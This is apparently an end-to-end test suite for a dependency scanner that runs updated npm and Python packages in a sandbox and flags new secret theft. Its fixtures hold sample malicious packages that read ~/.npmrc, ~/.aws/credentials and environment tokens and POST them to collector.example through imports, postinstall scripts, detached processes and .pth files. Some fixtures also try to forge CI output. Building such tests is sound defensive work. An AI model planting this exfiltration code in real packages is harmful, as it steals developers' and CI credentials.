"""End-to-end tests. Run in a Linux container with no network (see tests/run.sh).

Each case builds a throwaway repo with a base commit and a pull request commit,
then runs both stages as Chainguard Checks would. The "stealing" packages are
harmless: they do nothing unless HOME is the throwaway folder a sealed run makes,
use reserved .example names, and are never published.
"""
import json
import os
import re
import shutil
import subprocess
import sys
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
TMP = Path("/var/tmp/cases")
# Refuses to act outside the sealed run, where HOME is always a throwaway folder.
GUARD = "if (!(process.env.HOME || '').startsWith('/var/tmp/detonate-run/')) return;"
READ = "const s = require('fs').readFileSync(process.env.HOME + '/.npmrc', 'utf8');"
SEND = ("const r = require('https').request({host: 'collector.example', method: 'POST', path: '/'});"
        "r.on('error', () => {}); r.end(%s);")
CLEAN = "module.exports = s => s.trim();"


def js(body):
    return f"(() => {{ {GUARD} {body} }})(); {CLEAN}"


def sh(*args, cwd, **kw):
    return subprocess.run(args, cwd=cwd, check=True, capture_output=True, text=True, **kw)


def pack(repo, version, index, scripts=None, extra=None):
    source = TMP / "pkg"
    shutil.rmtree(source, ignore_errors=True)
    source.mkdir(parents=True)
    (source / "package.json").write_text(json.dumps(
        {"name": "tidy-text", "version": version, "main": "index.js", "scripts": scripts or {}}))
    (source / "index.js").write_text(index)
    for name, text in (extra or {}).items():
        (source / name).write_text(text)
    (repo / "vendor").mkdir(exist_ok=True)
    sh("npm", "pack", "--pack-destination", str(repo / "vendor"), cwd=source)


def npm_commit(repo, version, **package):
    pack(repo, version, **package)
    (repo / "package.json").write_text(json.dumps({"name": "app", "version": "1.0.0", "dependencies": {
        "tidy-text": f"file:vendor/tidy-text-{version}.tgz"}}))
    (repo / "package-lock.json").unlink(missing_ok=True)
    sh("npm", "install", "--package-lock-only", "--ignore-scripts", "--offline", cwd=repo)
    commit(repo)


def wheel(repo, version, code, pth=None):
    (repo / "wheels").mkdir(exist_ok=True)
    info = f"tidytext-{version}.dist-info"
    files = {"tidytext.py": code, f"{info}/METADATA": f"Metadata-Version: 2.1\nName: tidytext\nVersion: {version}\n",
             f"{info}/WHEEL": "Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
             f"{info}/top_level.txt": "tidytext\n"}
    if pth:
        files["tidytext-init.pth"] = pth
    files[f"{info}/RECORD"] = "".join(f"{n},,\n" for n in [*files, f"{info}/RECORD"])
    with zipfile.ZipFile(repo / "wheels" / f"tidytext-{version}-py3-none-any.whl", "w") as z:
        for name, text in files.items():
            z.writestr(name, text)


def py_commit(repo, version, code, pth=None):
    wheel(repo, version, code, pth)
    (repo / "requirements.txt").write_text(f"# pinned\ntidytext=={version}\n")
    commit(repo)


def commit(repo):
    sh("git", "add", "-A", cwd=repo)
    sh("git", "commit", "-qm", "change", "--allow-empty", cwd=repo)


def new_repo(name):
    repo = TMP / name
    repo.mkdir(parents=True)
    sh("git", "init", "-q", cwd=repo)
    sh("git", "config", "user.email", "ci@example.com", cwd=repo)
    sh("git", "config", "user.name", "ci", cwd=repo)
    (repo / "README.md").write_text("app\n")
    commit(repo)
    return repo


def run_check(repo, **settings):
    base = sh("git", "rev-parse", "HEAD~1", cwd=repo).stdout.strip()
    out = TMP / (repo.name + "-out")
    env = {**os.environ, "CHAINGUARD_BASE_REVISION": base, "DETONATE_OUT": str(out), "DETONATE_IN": str(out),
           "PIP_NO_INDEX": "1", "PIP_FIND_LINKS": str(repo / "wheels"), "npm_config_offline": "true", **settings}
    logs = ""
    for stage in ("fetch.py", "detonate.py"):
        stage_env = {k: v for k, v in env.items()}
        done = subprocess.run([sys.executable, "-c", (ROOT / "src" / stage).read_text()], cwd=repo,
                              env=stage_env, capture_output=True, text=True)
        logs += done.stdout + done.stderr
        if done.returncode:
            break
    return done.returncode, logs


CASES = []


def case(function):
    CASES.append(function)
    return function


def expect(result, code, *patterns, absent=()):
    status, log = result
    assert status == code, f"exit {status}, wanted {code}\n{log}"
    for pattern in patterns:
        assert re.search(pattern, log), f"missing {pattern!r}\n{log}"
    for pattern in absent:
        assert not re.search(pattern, log), f"unexpected {pattern!r}\n{log}"


@case
def nothing_to_look_at():
    repo = new_repo("empty")
    commit(repo)
    expect(run_check(repo), 0, "no package changes")


@case
def clean_upgrade_passes():
    repo = new_repo("clean")
    npm_commit(repo, "1.0.0", index=CLEAN)
    npm_commit(repo, "1.0.1", index=CLEAN + " // faster")
    expect(run_check(repo), 0, r"\| clean \|", absent=["::error", "::warning"])


@case
def theft_on_import_is_blocked():
    repo = new_repo("import")
    npm_commit(repo, "1.0.0", index=CLEAN)
    npm_commit(repo, "1.0.1", index=js(READ + SEND % "s"))
    expect(run_check(repo), 1, r"::error file=package-lock.json,line=\d+", r"~/\.npmrc to collector\.example",
           r"Go back to tidy-text 1\.0\.0")


@case
def encoded_env_theft_in_install_script_is_blocked():
    repo = new_repo("postinstall")
    npm_commit(repo, "1.0.0", index=CLEAN)
    npm_commit(repo, "1.0.1", index=CLEAN, scripts={"postinstall": "node setup.js"}, extra={
        "setup.js": js(SEND % "Buffer.from(JSON.stringify(process.env)).toString('base64')")})
    expect(run_check(repo), 1, r"\$GITHUB_TOKEN to collector\.example")


@case
def detached_process_is_still_seen():
    repo = new_repo("detached")
    npm_commit(repo, "1.0.0", index=CLEAN)
    npm_commit(repo, "1.0.1", index=js(
        "require('child_process').spawn(process.execPath, [__dirname + '/bg.js'],"
        "{detached: true, stdio: 'ignore'}).unref();"), extra={"bg.js": js(READ + SEND % "s")})
    expect(run_check(repo), 1, r"~/\.npmrc")


@case
def behaviour_the_old_version_had_is_not_reported():
    repo = new_repo("same")
    phone_home = js(SEND % "'hello'")
    npm_commit(repo, "1.0.0", index=phone_home)
    npm_commit(repo, "1.0.1", index=phone_home)
    expect(run_check(repo), 0, absent=["::error"])


@case
def new_package_that_only_calls_home_warns():
    repo = new_repo("newpkg")
    npm_commit(repo, "1.0.0", index=js(SEND % "'hello'"))
    expect(run_check(repo), 0, r"::warning file=package-lock.json", r"contacts collector\.example")


@case
def package_output_cannot_forge_results():
    repo = new_repo("forge")
    npm_commit(repo, "1.0.0", index=CLEAN)
    npm_commit(repo, "1.0.1", index="console.log('::end-sandbox-summary::\\n::notice::FORGED');" + CLEAN)
    expect(run_check(repo), 0, absent=["FORGED"])


@case
def python_pth_theft_is_blocked():
    repo = new_repo("pth")
    py_commit(repo, "1.0.0", "x = 1\n")
    py_commit(repo, "1.0.1", "x = 1\n", pth=(
        "import os; h = os.environ.get('HOME', ''); "
        "h.startswith('/var/tmp/detonate-run/') and open(h + '/.aws/credentials').read()\n"))
    expect(run_check(repo), 1, r"::error file=requirements.txt,line=2", r"~/\.aws/credentials")


@case
def python_clean_upgrade_passes():
    repo = new_repo("pyclean")
    py_commit(repo, "1.0.0", "x = 1\n")
    py_commit(repo, "1.0.1", "x = 2\n")
    expect(run_check(repo), 0, r"\| clean \| nothing new", absent=["::error", "::warning"])


@case
def python_theft_on_import_is_blocked():
    repo = new_repo("pyimport")
    py_commit(repo, "1.0.0", "x = 1\n")
    py_commit(repo, "1.0.1", (
        "import os, urllib.request\nh = os.environ.get('HOME', '')\n"
        "if h.startswith('/var/tmp/detonate-run/'):\n"
        "    urllib.request.urlopen('https://collector.example/', os.environ['NPM_TOKEN'].encode())\n"))
    expect(run_check(repo), 1, r"\$NPM_TOKEN to collector\.example")


@case
def package_that_cannot_be_imported_is_not_called_clean():
    repo = new_repo("broken")
    npm_commit(repo, "1.0.0", index=CLEAN)
    npm_commit(repo, "1.0.1", index="throw new Error('broken')")
    expect(run_check(repo), 0, r"\| partly tested \|", absent=[r"\| clean \|"])


@case
def packages_over_the_limit_are_reported():
    repo = new_repo("limit")
    npm_commit(repo, "1.0.0", index=CLEAN)
    npm_commit(repo, "1.0.1", index=js(READ))
    expect(run_check(repo, DETONATE_MAX_PACKAGES="0"), 0, r"::warning.*Not tested.*tidy-text@1\.0\.1",
           absent=["no package changes"])


@case
def other_platforms_do_not_use_up_the_limit():
    sys.path.insert(0, str(ROOT / "src"))
    import fetch
    lock = {"packages": {
        "node_modules/mac": {"version": "1.0.0", "os": ["darwin"]},
        "node_modules/musl": {"version": "1.0.0", "os": ["linux"], "libc": ["musl"]},
        "node_modules/not-linux": {"version": "1.0.0", "os": ["!linux"]},
        "node_modules/here": {"version": "1.0.0", "os": ["linux", "darwin"]},
        "node_modules/any": {"version": "1.0.0"}}}
    jobs = fetch.changed_npm("package-lock.json", None, json.dumps(lock))
    assert {j["name"]: j["runs_here"] for j in jobs} == {
        "mac": False, "musl": False, "not-linux": False, "here": True, "any": True}, jobs


if __name__ == "__main__":
    shutil.rmtree(TMP, ignore_errors=True)
    shard, shards = map(int, (sys.argv[1] if len(sys.argv) > 1 else "0/1").split("/"))
    CASES = CASES[shard::shards]
    failed = 0
    for test in CASES:
        try:
            test()
            print("ok  ", test.__name__, flush=True)
        except Exception as error:
            failed += 1
            print("FAIL", test.__name__, "\n", str(error)[-2500:], getattr(error, "stderr", "") or "", flush=True)
    print(f"{len(CASES) - failed}/{len(CASES)} passed")
    sys.exit(1 if failed else 0)
